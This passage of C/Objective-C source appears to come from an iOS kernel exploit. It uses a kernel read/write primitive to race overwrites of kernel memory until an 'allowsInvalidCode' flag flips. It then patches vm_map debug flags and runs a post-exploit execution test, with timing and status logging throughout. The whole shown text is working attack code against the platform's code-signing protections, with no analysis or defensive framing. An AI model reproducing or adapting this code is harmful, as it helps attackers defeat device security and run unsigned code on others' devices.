                              if ((uint32_t)(preQ & 0xffffffffULL) != oSel) { landed++; break; }
                          }
                          if (krw_kwrite64_exact_noreadback(pA, modQ0) != KRWStatusOK) break;
                          wOK++;
                          uint64_t nq = 0;
                          if (!TXMP1Read(pA, &nq, 8)) break;
                          uint32_t nsel = (uint32_t)(nq & 0xffffffffULL);
                          if (nsel != oSel) { landed++; break; }
                      }
                      uint8_t ab = 0;
                      if (TXMP1Read(txmAS + 0x30, &ab, 1) && (ab & 1)) {
                          hit = YES; allowAfter = ab;
                          TXMP1_LOG(@"RACE HIT! allowsInvalidCode=%u after wOK=%llu snaps=%d catAseen=%llu catBseen=%llu",
                                    ab, (unsigned long long)wOK, snapCount, (unsigned long long)catAseen, (unsigned long long)catBseen);
                          break;
                      }
                  }
              }
              clock_gettime(CLOCK_MONOTONIC, &tsNow);
              double elapsed = (double)(tsNow.tv_sec - tsStart.tv_sec) + (double)(tsNow.tv_nsec - tsStart.tv_nsec) / 1e9;
              double sinceLog = (double)(tsNow.tv_sec - tsLog.tv_sec) + (double)(tsNow.tv_nsec - tsLog.tv_nsec) / 1e9;
              if (sinceLog >= 1.0 || hit) {
                  tsLog = tsNow;
                  uint8_t abNow = 0; TXMP1Read(txmAS + 0x30, &abNow, 1); allowAfter = abNow;
                  TXMP1_LOG(@"RACE t=%.1fs mode=%d snaps=%d strictSeen=%llu catA=%llu catB=%llu wOK=%llu landed=%llu allow=%u ops=%llu",
                            elapsed, (int)gP1mMode, snapCount, (unsigned long long)strictSeen,
                            (unsigned long long)catAseen, (unsigned long long)catBseen,
                            (unsigned long long)wOK, (unsigned long long)landed, allowAfter, (unsigned long long)gECycles);
              }
              if (elapsed >= 30.0) {
                  TXMP1_LOG(@"RACE ended 30s wOK=%llu landed=%llu allowByte=%u", (unsigned long long)wOK, (unsigned long long)landed, allowAfter);
                  break;
              }
          }
      }

      TXMP1Read(txmAS + 0x30, &allowAfter, 1);
      gEStop = 1;
      __sync_synchronize();
      pthread_join(wth, NULL);
      uint32_t csflagsEnd = 0;
      TXMP1Read(procRO + 0x24, &csflagsEnd, 4);
      TXMP1_LOG(@"FINAL allowByte=%u csflags=%#x (init=%#x)", allowAfter, csflagsEnd, csflags0);
      free(buf);

      if (allowAfter & 1) {
          // Set vm_map debug flags on ordinary RW vm_map struct (plain str flags, verified non-SPTM)
          uint64_t f8q = TXMP1Read64(map + 0xf8);
          uint64_t newF8 = (f8q | 0x800ULL) & ~0x4ULL;
          TXMP1_LOG(@"vm_map+0xf8 before=%#llx afterTarget=%#llx", (unsigned long long)f8q, (unsigned long long)newF8);
          if (f8q != newF8) {
              int ws = krw_kwrite64_exact_noreadback(map + 0xf8, newF8);
              uint64_t f8After = TXMP1Read64(map + 0xf8);
              TXMP1_LOG(@"vm_map+0xf8 write status=%d now=%#llx", ws, (unsigned long long)f8After);
          }
      }

      int ds = krw_deinit();
      TXMP1_LOG(@"TXMP1 DONE krw_deinit=%d PASS", ds);
      if ((allowAfter & 1) && ds == KRWStatusOK) {
          // Safe now: socket queues restored, SIGKILL cannot panic phone. Runner keeps stream open 4s after DONE.
          P1mPostDeinitExecTest();
      }
      finish(ds == KRWStatusOK);
    });
}
